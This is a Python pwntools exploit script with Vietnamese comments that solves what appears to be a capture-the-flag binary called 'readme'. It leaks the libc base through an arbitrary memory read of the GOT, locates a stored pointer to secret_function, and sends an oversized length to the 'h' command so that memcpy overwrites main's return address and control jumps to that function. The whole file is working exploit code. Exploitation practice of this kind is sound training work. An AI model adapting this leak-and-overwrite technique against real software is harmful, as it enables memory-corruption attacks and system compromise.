#!/usr/bin/env python3
from pwn import *
import struct

# ── cấu hình ──────────────────────────────────────────────────────────────────
context.arch = 'amd64'
context.log_level = 'info'

elf  = ELF('./readme')
libc = ELF('./libc.so.6')

BINARY_BASE = 0x400000
RET_OFFSET  = 304          # offset từ local_128 đến return address

# ── helper ────────────────────────────────────────────────────────────────────
def read_bytes(io, addr, length):
    io.sendline(b'r')
    io.sendline(hex(addr)[2:].encode())
    io.sendline(hex(length)[2:].encode())
    return io.recv(length)

def read_hex_mode(io, src, length):
    """dùng 'h' – triggers memcpy overflow nếu length > 256"""
    io.sendline(b'h')
    io.sendline(hex(src)[2:].encode())
    io.sendline(hex(length)[2:].encode())
    # đọc hết hex output
    io.recvn(length * 2)

# ── bước 1: địa chỉ secret_function ──────────────────────────────────────────
S = elf.symbols['secret_function']
log.success(f"secret_function @ {hex(S)}")

S_bytes = p64(S)   # 8 bytes little-endian

# ── bước 2: tìm S trong binary được map tại BINARY_BASE ──────────────────────
binary_data = open('./readme', 'rb').read()
binary_size  = len(binary_data)

idx = binary_data.find(S_bytes)
if idx == -1:
    log.warning("S không có trong .text/.data; thử scan memory runtime")
    src_addr = None
else:
    vaddr_of_S = BINARY_BASE + idx
    src_addr   = vaddr_of_S - RET_OFFSET
    log.info(f"Tìm thấy S tại file offset {hex(idx)} → vaddr {hex(vaddr_of_S)}")
    log.info(f"src = {hex(src_addr)}")

# ── bước 2b (dự phòng): scan qua r mode khi chạy ─────────────────────────────
def find_S_in_memory(io, S_bytes):
    """
    Nếu binary_data.find thất bại (symtab không map), 
    scan runtime qua arbitrary read.
    """
    SCAN_START = BINARY_BASE
    SCAN_SIZE  = 0x4000   # scan 16KB từ base
    chunk = read_bytes(io, SCAN_START, SCAN_SIZE)
    idx = chunk.find(S_bytes)
    if idx != -1:
        return SCAN_START + idx
    
    # Scan libc range sau khi đã leak base
    return None

# ── bước 3: leak libc (để scan libc nếu cần + tính environ) ──────────────────
def exploit():
    # io = remote('host', port)
    io = process(['./readme'], env={'LD_PRELOAD': './libc.so.6'})

    io.recvuntil(b'GO\n')

    # Leak libc base qua GOT (binary no PIE → GOT tại địa chỉ cố định)
    puts_got  = elf.got['puts']
    puts_addr = u64(read_bytes(io, puts_got, 8))
    libc_base = puts_addr - libc.symbols['puts']
    log.success(f"libc base: {hex(libc_base)}")

    # Tìm src (từ binary hoặc runtime scan)
    global src_addr
    if src_addr is None or src_addr < BINARY_BASE:
        found = find_S_in_memory(io, S_bytes)
        if found:
            src_addr = found - RET_OFFSET
            log.info(f"src (từ runtime scan): {hex(src_addr)}")
        else:
            # Nếu vẫn không thấy, thử tìm trong libc pages
            # (hiếm nhưng có thể có trong các bảng exception handling)
            log.error("Không tìm thấy S trong memory – kiểm tra bằng pwndbg")
            return

    # ── bước 4: overflow ──────────────────────────────────────────────────────
    # memcpy(local_128, src_addr, 312)
    # → bytes [304:312] từ src_addr = S = &secret_function
    # → ghi đè return address của main
    log.info(f"Gửi 'h' overflow với src={hex(src_addr)}, length=312")
    read_hex_mode(io, src_addr, 312)

    # ── bước 5: trigger return ────────────────────────────────────────────────
    # Gửi input không hợp lệ → goto LAB_00401472 → return 0 → secret_function!
    io.sendline(b'q')

    io.recvuntil(b'flag')   # hoặc io.interactive()
    log.success(io.recvline().decode())
    io.interactive()

exploit()